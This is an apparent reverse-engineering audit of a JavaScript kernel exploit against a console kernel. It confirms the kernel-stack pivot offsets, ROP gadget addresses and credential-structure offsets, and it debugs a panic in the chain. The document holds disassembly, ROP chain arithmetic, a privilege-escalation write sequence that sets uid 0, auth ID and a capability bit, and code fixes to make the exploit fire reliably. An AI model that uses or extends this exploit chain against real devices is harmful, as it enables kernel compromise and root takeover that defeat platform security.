# Plant mapping + restore values — static audit of `dce_cap62.js` against 14.22 `kernel.elf`

**Scope:** (a) does `P+WOFF+0x30` alias the kstack `[S+0x30]` exactly; (b) are `Sval` / `Cval` /
`SAVED_k` correct. Static RE only (`14.22/kernel.elf`, unslid base `0xffffffff80210000`,
file offset = `VA - 0xffffffff80200000`). No files were modified.

**Reference fire (operator beacon, slide `0x562EC8F0`):**

```
gate=CLEAN|S=ffffffffd711f414
pivot C=ffffff80abc970b8(x1) S=ffffff80abc974b8 restores=12
   [S+0x30]orig=ffffffffd7133bb7  [S+0x80]orig=ffffffffd71339fc  [S+0x28]=ffffff80abc97530
WBUF-LANDED=YES recvlen=0x500 WBUF[0]=0xffffffffd678603a
```

---

## VERDICT

| Question | Verdict | Confidence |
|---|---|---|
| (a) `P+WOFF+0x30` → kstack `[S+0x30]` exactly? | **CORRECT — no off-by-one, no misalignment.** Proven twice (gate identity + page-offset identity). | **High (proven)** |
| (b) `Sval = bb(0x34e0)-0x78`, `Cval = Sval-0x400`, `SAVED_k = bb(0x34e8+8k)`, k=0..10? | **CORRECT — K=0x78, the 11-slot window, and the "dead `[S+0x40]`" claim are all proven from disassembly.** | **High (proven)** |

**Neither suspect 1 nor suspect 2 is the panic.** The frame geometry, the plant targets, the restore
slot set, the TD derivation, all 8 gadgets, and `td_ucred`/`cr_uid`/authid/caps offsets are
byte-verified correct. The panic must come from one of the four residual suspects in §5 — ranked,
with exact one-line gates/corrections for each.

---

## 1. Ground truth: the parked frame, recovered from `kernel.elf`

The park path is **`cv_wait_sig` → `sleepq_wait_sig` → `sleepq_catch_signals` → `sleepq_switch` →
`mi_switch` → `cpu_switch`**. Every frame boundary below is disassembled, not assumed.

### 1.1 `mi_switch` = `0xffffffff80e32a30`; `[S]` is its `cpu_switch` return

```
ffffffff80e32a30  55              push rbp          ; prologue: rbp,r15,r14,r12,rbx — NO sub rsp
ffffffff80e32a31  48 89 e5        mov  rbp, rsp
ffffffff80e32a34  41 57           push r15
ffffffff80e32a36  41 56           push r14
ffffffff80e32a38  41 54           push r12
ffffffff80e32a3a  53              push rbx
ffffffff80e32a3b  65 4c 8b 3c 25 00 00 00 00   mov r15, gs:[0]      ; r15 = curthread
...
ffffffff80e32b1f  e8 8c f2 a8 ff  call 0xffffffff808c1db0           ; cpu_switch  -> pushes RA at S
ffffffff80e32b24  65 48 8b 3c 25 18 00 00 00   mov rdi, gs:[0x18]   ; <== [S] (resume RA)
ffffffff80e32b2d  48 85 ff        test rdi, rdi
ffffffff80e32b30  74 18           je   0xffffffff80e32b4a
ffffffff80e32b32  31 c0           xor  eax, eax                      ; path A: deadthread reap
ffffffff80e32b34  65 48 89 04 25 18 00 00 00   mov gs:[0x18], rax
ffffffff80e32b3d  5b 41 5c 41 5e 41 5f 5d      pop rbx/r12/r14/r15/rbp
ffffffff80e32b45  e9 f6 8f f8 ff  jmp  0xffffffff80dbbb40            ; thread_stash tail-call
ffffffff80e32b4a  5b 41 5c 41 5e 41 5f 5d      pop rbx/r12/r14/r15/rbp   ; path B
ffffffff80e32b52  c3              ret                                 ; <== consumes [S+0x30]
```

⇒ `[S]=0x80e32b24`, `[S+0x08..0x28]` = mi_switch's saved `rbx/r12/r14/r15/rbp`, and **`[S+0x30]` is
mi_switch's own return address — the hijack cell.** Both exit arms consume it (path A only defers it
through `thread_stash`'s `ret`; `thread_stash` pushes *below* `S+0x30`, so the ENTRY cells are safe
on that arm too).

### 1.2 `[S+0x30] = 0x80e472c7` pins the caller: `sleepq_catch_signals` = `0xffffffff80e47180`

`mi_switch` is reached by a **tail jump**, which is why its RA belongs to `scs`'s call site:

```
ffffffff80e4705c  e9 cf b9 fe ff  jmp 0xffffffff80e32a30   ; sleepq_switch(0x80e46fd0) tail-jumps
                                                           ; after add rsp,8 / pop rbx,r14,r15,rbp
```
(byte-scan of the whole `.text` for rel32 edges to `0xffffffff80e32a30`: 19 `call` + **1 `jmp` @
`0x80e4705c`**.)

`sleepq_catch_signals` prologue and call site:

```
ffffffff80e47180  55              push rbp            ; rbp_scs = &saved-rbp
ffffffff80e47181  48 89 e5        mov  rbp, rsp
ffffffff80e47184  41 57 41 56 41 55 41 54 53       push r15,r14,r13,r12,rbx    (0x28)
ffffffff80e4718d  48 83 ec 18     sub  rsp, 0x18                                (0x18)
...
ffffffff80e472c2  e8 09 fd ff ff  call 0xffffffff80e46fd0   ; sleepq_switch  -> pushes 0x80e472c7
ffffffff80e472c7  e9 f1 00 00 00  jmp  0xffffffff80e473bd   ; <== [S+0x30] original
```

rsp after the prologue = `rbp_scs - 0x40`; the `call` pushes at `rbp_scs - 0x48` = `S+0x30`.

> **⇒ `rbp_scs = S + 0x78`. K = 0x78 is PROVEN.**
> And `mi_switch` saves exactly that `rbp` at `[S+0x28]` (`sleepq_switch` restores `rbp` before its
> tail jump, so the `rbp` mi_switch pushes *is* `rbp_scs`).
> **`[S+0x28] == S+0x78` — `Sval = bb(0x34e0) - 0x78` is the true frame base.**

### 1.3 The epilogue defines the restore window exactly

```
ffffffff80e473bd  44 89 e0        mov  eax, r12d       ; <== 0x80e472c7 jumps here
ffffffff80e473c0  48 83 c4 18     add  rsp, 0x18       ; skips [S+0x38],[S+0x40],[S+0x48]
ffffffff80e473c4  5b              pop  rbx             ; [S+0x50]
ffffffff80e473c5  41 5c           pop  r12             ; [S+0x58]
ffffffff80e473c7  41 5d           pop  r13             ; [S+0x60]   <-- Correction B slot
ffffffff80e473c9  41 5e           pop  r14             ; [S+0x68]
ffffffff80e473cb  41 5f           pop  r15             ; [S+0x70]
ffffffff80e473cd  5d              pop  rbp             ; [S+0x78]
ffffffff80e473ce  c3              ret                  ; [S+0x80]   <-- Correction A, LIVE RA
```

and the `[S+0x80]` value is confirmed by `sleepq_wait_sig`:

```
ffffffff80e47100  55 48 89 e5 41 56 53   push rbp; mov rbp,rsp; push r14; push rbx
ffffffff80e47107  e8 74 00 00 00         call 0xffffffff80e47180
ffffffff80e4710c  89 c3                  mov ebx, eax        ; <== [S+0x80] original
```

**This is an exact match for the StableEpilogue spec.** `restores=12` decomposes as
`SVA + SVA_M30 + 10×SAVED_k` (k = 0,1,3..10), with `k=2` replaced by the `0xC0DE` marker.

---

## 2. (a) PLANT TARGET MAPPING — **CORRECT**

### 2.1 The derivation chain

```js
const SZ = 0x40000, DMALEN = 0x40000;
const DST = 0x600010000n, P = 0x600100000n;
const WOFF = 0x34b8n;   // comment "page3 +0x4b8 ... 0x8c45f414" is STALE text, value is right
// BATCH1 read packet:  src = P, dst = DST, size = DMALEN
c.push(st(CMD + 0x08n, P)); c.push(st(CMD + 0x10n, DST)); c.push(st(CMD + 0x18n, BigInt(DMALEN)));
// BATCH3 write packets:
c.push(st(CMDW  + 0x08n, WBUF));        c.push(st(CMDW  + 0x10n, P + WOFF + 0x30n));   // ENTRY
c.push(st(CMDW2 + 0x08n, WBUF + 0x100n)); c.push(st(CMDW2 + 0x10n, P + WOFF - 0x400n)); // BODY
```

The read is a **flat 1:1 copy of the whole `0x40000` region**, so `DST+X` ≡ `P+X` ≡ the same physical
byte for every `X`. `WOFF` is therefore an offset *into `P`*, not a frame-relative fudge — there is
no second indirection that could be off by one.

### 2.2 Proof 1 — the CLEAN gate defines `WOFF` as `S`

`poc_run2` fires only when `bb(0x34b8) === 0x80e32b24 + SLIDE` and `bb(0x3538) === 0x80e4710c + SLIDE`.
The beacon's `S=ffffffffd711f414` minus slide `0x562EC8F0` = **`0xffffffff80e32b24`** exactly, and
`[S+0x80]orig = 0xffffffffd71339fc` − slide = **`0xffffffff80e4710c`** exactly. So at plant-build
time, region offset `0x34b8` *is* the kstack VA `S`:

```
P + 0x34b8 + 0x30  ==  S + 0x30   (ENTRY -> P+0x34e8)
P + 0x34b8 - 0x400 ==  S - 0x400  ==  C   (BODY -> P+0x30b8)
```

### 2.3 Proof 2 — independent page-offset identity (rules out a lucky content match)

`Sval` is derived from frame *content* (`[S+0x28]-0x78`), completely independently of `WOFF`:

```
Sval              = 0xffffff80abc974b8
Sval & 0x3fff     = 0x34b8   == WOFF            <-- offset inside the 16 KiB page
Sval & ~0x3fff    = 0xffffff80abc94000          <-- 0x4000-aligned kstack page base
Cval & 0x3fff     = 0x30b8   == WOFF-0x400
(Sval+0x30)&0x3fff= 0x34e8   == WOFF+0x30
```

Two independently derived quantities agree on the page offset to the byte. A ±8 / ±0x10 /
±0x28 error in `K` would break this identity. **It holds. The ENTRY lands on `[S+0x30]`, not
`[S+0x28]` and not `[S+0x38]`.**

### 2.4 In-page containment (no cross-page plant)

Both plant targets live in **page 0 of `P`** — the one page the frame was located in — so a single
reclaimed page carries both:

| write | src | dst (user/GPU VA) | region off | kstack VA | len |
|---|---|---|---|---|---|
| CMDW (ENTRY) | `WBUF+0x000` | `P+0x34e8` | `0x34e8` (<0x4000) | `[S+0x30]` | `ENTRY.length*8` = **0x10** |
| CMDW2 (BODY) | `WBUF+0x100` | `P+0x30b8` | `0x30b8` (<0x4000) | `[C] = [S-0x400]` | `BODY.length*8` = **0x2F0** |

(cell counts parsed from the source: `ENTRY` = 2 cells, `BODY` = 94 cells.)

The body spans `C .. C+0x2F0` = `S-0x400 .. S-0x110` — it stops **0x110 bytes below `S`**, so it
cannot touch `[S..S+0x28]` (the mi_switch saves the resume depends on). The ENTRY writes exactly 2
qwords and cannot reach `[S+0x40]` or beyond. **Both DMA extents are correct and non-overlapping.**

### 2.5 Pivot arithmetic re-walked at instruction level

```
mi_switch ret @0x80e32b52 : RIP <- [S+0x30] = G_POPRSP+slide , rsp = S+0x38
G_POPRSP  0x8049974a : 5c  pop rsp   -> rsp = [S+0x38] = Cval
                       c3  ret       -> RIP = [C] = BODY[0] = G_LEARAX+slide , rsp = C+8
G_LEARAX  0x80459440 : 48 8d 44 24 08  lea rax,[rsp+8] -> rax = C+0x10 = S-0x3f0
                       f3 c3           repz ret
BODY[2..3]: rcx=0x450 ; add rax,rcx  -> rax = S-0x3f0+0x450 = S+0x60     <-- matches the comment
BODY[4]  : mov rax,[rax]             -> rax = *(S+0x60) = TD
```

`Cval = Sval - 0x400` is consistent with the `lea rsp+8 / +0x450` literal-free addressing: the body
*self-locates* via `rsp`, so an error in `Cval` would simultaneously break the pivot **and** the TD
fetch. Both are coherent. **`Cval` correct.**

---

## 3. (b) RESTORE VALUES — **CORRECT**

### 3.1 The `orig` RAs are valid slid `.text` (frame locate is sound)

| read | DST off | beacon value | − slide `0x562EC8F0` | symbol |
|---|---|---|---|---|
| `[S]` | `0x34b8` | `0xffffffffd711f414` | `0xffffffff80e32b24` | mi_switch, after `call cpu_switch` |
| `[S+0x30]` | `0x34e8` | `0xffffffffd7133bb7` | `0xffffffff80e472c7` | scs, after `call sleepq_switch` |
| `[S+0x80]` | `0x3538` | `0xffffffffd71339fc` | `0xffffffff80e4710c` | sleepq_wait_sig, after `call scs` |
| `[S+0x28]` | `0x34e0` | `0xffffff80abc97530` | — | kstack VA = `S+0x78` = `rbp_scs` |

All three code values land on **exact instruction boundaries of the exact functions the frame model
predicts** (§1). A mis-located frame cannot produce three self-consistent, correctly-spaced
`.text` addresses plus a correctly-offset stack pointer. **The frame locate and the `bb()` offsets
are right.**

### 3.2 The SAVED loop covers exactly `[S+0x30 .. S+0x80]`, k = 0..10

```js
else if ((v & 0xffffffffffffff00n) === SAVED_BASE) {
  const k = Number(v & 0xffn);
  restore_pairs.push([off, bb(0x34e8 + k * 8)]);   // DST[WOFF+0x30+8k] == pristine [S+0x30+8k]
}
```

| k | read `DST+` | writes | epilogue consumer (0x80e473bd..0x80e473ce) | planted value |
|---|---|---|---|---|
| 0 | 0x34e8 | `[S+0x30]` | mi_switch `ret` target | `SAVED_0` (= `0x80e472c7`+slide) |
| 1 | 0x34f0 | `[S+0x38]` | skipped by `add rsp,0x18` | `SAVED_1` |
| 2 | — | `[S+0x40]` | skipped by `add rsp,0x18` | `0xC0DE` marker |
| 3 | 0x3500 | `[S+0x48]` | skipped by `add rsp,0x18` | `SAVED_3` |
| 4 | 0x3508 | `[S+0x50]` | `pop rbx` | `SAVED_4` |
| 5 | 0x3510 | `[S+0x58]` | `pop r12` | `SAVED_5` |
| 6 | 0x3518 | `[S+0x60]` | `pop r13` | `SAVED_6` |
| 7 | 0x3520 | `[S+0x68]` | `pop r14` | `SAVED_7` |
| 8 | 0x3528 | `[S+0x70]` | `pop r15` | `SAVED_8` |
| 9 | 0x3530 | `[S+0x78]` | `pop rbp` | `SAVED_9` |
| 10 | 0x3538 | `[S+0x80]` | `ret` | `SAVED_10` (= `0x80e4710c`+slide) |

**11 slots, k = 0..10 inclusive — exact, no off-by-one.** `restores=12` = `10 SAVED + SVA + SVA_M30`;
`nc=1` = the single `C_MAGIC`. Matches the beacon.

**`[S+0x40]` (k=2) really is dead:** `add rsp,0x18` at `0x80e473c0` skips `[S+0x38..0x50)`, and the
only instruction between the resume entry and that `add` is `mov eax, r12d` — no `rbp`-relative
local is read on the post-wake path. (The one live local, `[rbp-0x2c]` = `S+0x4c`, is read at
`0x80e472bc` and `0x80e473cf` — both *before* the sleep, never after it.) **The `0xC0DE` marker is
safe.**

### 3.3 The `rax`-walk writes the right addresses

`GST = 0x8058ea87 : 48 89 48 60  mov [rax+0x60], rcx ; c3 ret`, started from
`G_POPRAX ; SVA_M30_MAGIC` ⇒ `rax = S-0x30`:

```
k=0 : [rax+0x60] = [S-0x30+0x60] = [S+0x30]      ✓
k   : rax += 8 each step -> [S+0x30+8k]          ✓   (k=10 -> rax = S+0x20 -> [S+0x80])  ✓
tail: G_POPRSP ; SVA_MAGIC -> rsp = S ; ret -> [S] = 0x80e32b24+slide (pristine, never planted) ✓
```

### 3.4 `[S+0x60]` really is `curthread` — the TD fetch is sound

`[S+0x60]` is `scs`'s **saved r13**, i.e. the `r13` of its caller chain. `sleepq_wait_sig`
(`0x80e47100`) only pushes `rbp/r14/rbx`, so it passes `r13` through untouched from
`cv_wait_sig` = **`0xffffffff8094c500`**:

```
ffffffff8094c500  55 48 89 e5 41 57 41 56 41 55 41 54 53   push rbp..rbx (r15,r14,r13,r12,rbx)
ffffffff8094c50d  48 83 ec 28                 sub rsp, 0x28
ffffffff8094c511  65 4c 8b 2c 25 00 00 00 00  mov r13, gs:[0]        ; <== r13 = curthread
...
ffffffff8094c69d  e8 5e aa 4f 00              call 0xffffffff80e47100 ; sleepq_wait_sig
ffffffff8094c6ae  49 8b 45 08                 mov rax, [r13 + 8]      ; td_proc
ffffffff8094c6bb  41 f6 85 ec 00 00 00 04     test byte [r13+0xec], 4 ; same field scs reads off gs:[0]
```

(`0x8094c500` has 35 callers and passes `[r12]` as the wait message ⇒ it is the `cv` wait family —
the `select(…, NULL timeout)` → `seltdwait` → `cv_wait_sig` path our parkers use.)

**⇒ `*(S+0x60) = curthread = TD`. The body's `TD`, `ucred` and RMW chain are correctly addressed.**

### 3.5 Every gadget and every struct offset in the planted image verified

| const | VA | bytes | decoded |
|---|---|---|---|
| `GPC` | `0x804993ba` | `59 c3` | `pop rcx ; ret` |
| `GADD` | `0x80b67b0d` | `48 01 c8 c3` | `add rax,rcx ; ret` |
| `GDEREF` | `0x8063310f` | `48 8b 00 c3` | `mov rax,[rax] ; ret` |
| `GOR` | `0x80a19154` | `48 09 08 c3` | `or [rax],rcx ; ret` |
| `GST` | `0x8058ea87` | `48 89 48 60 c3` | `mov [rax+0x60],rcx ; ret` |
| `G_LEARAX` | `0x80459440` | `48 8d 44 24 08 f3 c3` | `lea rax,[rsp+8] ; repz ret` |
| `G_POPRSP` | `0x8049974a` | `5c c3` | `pop rsp ; ret` |
| `G_POPRAX` | `0x80498da9` | `58 c3` | `pop rax ; ret` |

All eight are clean, single-effect, no stray prefixes. `WBUF[0]=0xffffffffd678603a` − slide =
`0xffffffff8049974a` = `G_POPRSP` ✓.

`td_ucred = td+0x140`, `cr_uid = ucred+0x04`, `cr_ruid = ucred+0x08` — from `sys_getuid`/`sys_geteuid`:

```
ffffffff804b0cb4  48 8b 87 40 01 00 00  mov rax, [rdi + 0x140]   ; td_ucred
ffffffff804b0cbb  8b 40 08              mov eax, [rax + 8]       ; cr_ruid   (getuid)
ffffffff804b0cd4  48 8b 87 40 01 00 00  mov rax, [rdi + 0x140]
ffffffff804b0cdb  8b 40 04              mov eax, [rax + 4]       ; cr_uid    (geteuid)
```

`ucred+0x58` = sceAuthId, `ucred+0x60` = sceCaps[0] (project-verified, `zzb-ucred-recipe.md:6-7`;
`cr_prison` is at `+0x30`, so `+0x60` is **not** a pointer field — the `|= 1<<62` cannot corrupt a
pointer). The rax trail checks out cell by cell:

```
rax=TD -> +0x140 -> deref = ucred -> +0x60                       ; or [rax],1<<62      CAP62
   rcx=-0x68 -> rax=ucred-0x08 ; mov [rax+0x60],rcx -> [ucred+0x58] = authid
   rcx=-0x54 -> rax=ucred-0x5c ; mov [rax+0x60],rcx -> [ucred+0x04] = 0  (cr_uid+cr_ruid) ROOT
```

### 3.6 The resume replays the natural wake bit-for-bit

After the 11 restores and `pop rsp←S ; ret←[S]`, execution re-enters `mi_switch+0x...24` with
`[S..S+0x28]` **never having been written** (ENTRY = 2 cells at `+0x30/+0x38`; BODY ≥ 0x110 below
`S`). `pop rbx/r12/r14/r15/rbp` therefore take pristine values, `ret` takes the restored
`0x80e472c7`, and `mov eax, r12d` at `0x80e473bd` reads the same `r12` the natural wake would have.
Only `rax`/`rcx` are dirty on arrival, and both are dead there. **The StableEpilogue design is
sound as written.**

---

## 4. One stale comment (cosmetic, no functional impact)

```js
const WOFF = 0x34b8n;   // "page3 +0x4b8: the cpu_switch-return saved-RIP (0x8c45f414)"
```
`0x34b8` is page 0 + `0x34b8` under the **16 KiB** page size this code actually uses
(`0x34b8 < 0x4000`), not "page3 +0x4b8" (that reading assumes 4 KiB pages). And `0x8c45f414` is the
same `[S]` captured under an *older boot's* slide (`0x8c45f414 − 0x80e32b24 = 0xB62C8F0`), not a
different symbol. The constant is right; only the prose is stale.

---

## 5. Residual suspects for the panic, ranked (outside (a)/(b), all with cheap gates)

Since the mapping and the values are proven correct, the panic is in one of these. Each entry gives
the exact check/correction.

### S1 — The PIVOT-C / SAVED patches are never proven to have landed in `WBUF` *(highest value, cheapest test)*

`poc_wbuf_verify()` proves only `WBUF[0] == G_POPRSP+slide` and `COPYLEN == 0x500` — i.e. that the
**socketpair copy** landed. It does **not** check the 13 `store_rax` descriptors that overwrite the
magics. If those did not land, `WBUF[1]` is still `C_MAGIC`, and the wake executes
`pop rsp ← 0xC0C0C0C0C0C0C0C0` → `ret` → **immediate, deterministic kernel panic with no beacon** —
exactly the observed signature. `WBUF[0]` is the one cell a patch *never* touches, so the existing
witness is blind to this failure by construction.

**Correction (add to `poc_wbuf_verify`, 3 lines, aborts instead of firing):**
```js
const wb1 = (BigInt(u32(read32(Number(WBUF)+12))) << 32n) | BigInt(u32(read32(Number(WBUF)+8)));
// WBUF[1] must be the patched Cval kstack VA, never the raw magic
WBUF_LANDED = WBUF_LANDED && wb1 !== C_MAGIC && (wb1 >> 40n) === 0xffffffn;
beacon_sync('FIRE', 'WBUF[1]=0x' + wb1.toString(16) + ' (want C=' + /*Cval*/ '' + ')');
```
Also beacon `WBUF[0x100+0x1Dn*8]`-class cells (any `SAVED_BASE`/`SVA` offset recorded in
`restore_pairs`) to prove the body patches too — the `restore_pairs` offsets are already in hand at
build time, so one re-read of `restore_pairs[0][0]` and `restore_pairs[nr-1][0]` after the copy pass
covers both ends.

### S2 — The frame image is up to two passes stale; it is never re-validated at plant time

`DST` is filled by **BATCH1 (pass 2)**. The gate, `Sval`, `Cval` and all 11 `SAVED_k` are read from
that image; the plant fires in **BATCH3 (pass 4)**, after ≥4 `beacon_sync` round-trips. The parked
threads sleep in `cv_wait_sig` with **PCATCH** — *any* signal delivered to the WebProcess in that
window makes all 64 return, run the chain's re-park `select(0,NULL,…)` and settle on a **shallower
frame**. The gate cannot see this: it re-reads the *stale userland copy*, not the kstack. Planting a
deep-frame ENTRY/BODY into a re-parked shallow frame writes the pivot into live data → panic.

**Correction:** re-submit the GPU **read** at the head of BATCH3 (the read packet in `CMD` is still
intact and `/dev/gc` is already opened there — one extra `ioc` descriptor), then re-assert
`bb(0x34b8) === wantS && bb(0x3538) === wantSP80 && bb(0x34e0) === Sval+0x78` *in the same pass*
before `iocW`. Ideal end-state: collapse read → gate → plant → wake into one batch.

### S3 — ENTRY is planted *before* BODY (loaded gun window)

```js
c.push(iocW);    // ENTRY -> [S+0x30]   <-- control-flow hijack armed FIRST
c.push(iocW2);   // BODY  -> [C]        <-- its target filled SECOND
```
Between the two DMA completions the thread is armed with a pivot into an **empty** `C`. Any wake in
that window (a signal to the process wakes every PCATCH sleeper) → `ret` into zeros → panic.

**Correction (one-line swap):** submit `iocW2` (BODY) first, `iocW` (ENTRY) last. The ENTRY must
always be the last byte written.

### S4 — `munmap(P, SZ)` at the tail of BATCH3

```js
c.push(sc(SYSCALL.munmap, [P, SZ]));   // "FIX A"
```
This runs **after** the `getuid`/`cap62_oracle` `store_abs` writes but **before** JS can read `DIAG`,
so a panic here produces precisely "console dark, no root-proof beacon" **even if the fire fully
succeeded**. `finding-dangling-resource.md:210-233` argues it is safe via the COW break, but flags it
itself: *"this inverts a standing rule, so test on a disposable boot first; if X were somehow still
P-wired the unwire would try to free a wired page and panic at 0x80db3860"* — and
`dce_cap62.js` / `finding-gpu-exec-CONFIRMED.md:135` carry the opposite standing rule
(`munmap(P)` → `vm_map_unwire_range` `0x804d13d0` → `gbase_gvmsw_unmap` `0x80c00ec0`). Note the COW
break the safety argument depends on requires a **CPU write to `P`**, and the current chain performs
none (`PAT` sentinels go to `FILL`; the `KSTACKSENTINEL` slot is empty) — so `P`'s entry may still be
backed by the original object, which is the unsafe case.

**Correction (free diagnostic):** drop the `munmap` for one fire. If the root proof then beacons,
S4 was the panic and the fire itself already worked. Re-introduce the teardown in a *later* pass,
after the beacons have been read.

### S5 — The gate does not verify the sleep **path**, only the frame **shape**

`[S]` + `[S+0x80]` identify "a thread inside `sleepq_wait_sig`" — shared by every `sleepq_wait_sig`
sleeper in the kernel, not just our `cv_wait_sig` parkers. A foreign sleeper at the same stack depth
would pass the gate, would **not** be woken by the pipe write, and whose `[S+0x60]` is not
`curthread` → garbage `TD` deref → panic. (The `0x34b8` depth match makes this unlikely but
unchecked.) Two free, exact invariants are available in the already-captured image:

```js
// [S+0xA0] -> DST+0x3558 : sleepq_wait_sig's RA == cv_wait_sig call site
bb(0x3558) === (0xffffffff8094c6a2n + SLIDE)
// [S+0x98] -> DST+0x3550 : cv_wait_sig's saved rbp == S + 0xF8
bb(0x3550) === (Sval + 0xF8n)
// [S+0x60] -> DST+0x3518 : TD must be a kernel pointer, never 0
(bb(0x3518) >> 40n) === 0xffffffn
```
(`rbp_cv = S+0xF8` derives from `cv_wait_sig`'s `0x28` pushes + `sub rsp,0x28`: the `call` at
`0x8094c69d` pushes at `rbp_cv-0x58 = S+0xA0`.) Add all three to the CLEAN gate and also beacon
`[S+0x60]` — it is the single most consequential unprinted value in the whole plant.

---

## Caveats

- Every kernel address here is **unslid**; running = `+SLIDE`. The reference fire's slide
  `0x562EC8F0` was re-derived from the beacon (`[S] − 0x80e32b24`) and cross-checks against all
  three captured `.text` values, so the slide used in the analysed fire was correct.
- The 14.22 ELF is the RE target; `.text` is byte-identical to 14.00 per project baseline. All
  disassembly above is from `kernel.elf` only — no console state was assumed.
- S1/S2/S3/S4 are **ranked hypotheses**, not observations; the (a)/(b) verdicts are proofs.
- `0x8094c500` is identified as the `cv` wait family from its argument shape (`[r12]` used as the
  wait message, lock-class dispatch on `rsi`) and 35 call sites; the exact FreeBSD symbol
  (`_cv_wait_sig` vs `_cv_timedwait_sig`) is not needed for any conclusion — the `r13 = gs:[0]`
  instruction at `0x8094c511` is what proves the TD derivation.

## Next step (single most decisive)

**Add the `WBUF[1] !== C_MAGIC` assertion to `poc_wbuf_verify` (S1) and swap `iocW`/`iocW2` (S3) —
then re-fire.** S1 is the only candidate that panics *deterministically* on every attempt with a
fully-correct WBUF base image, which is exactly what the console shows; it costs one read32 pair to
rule in or out, and converts the failure mode from "panic" to "safe MISS".
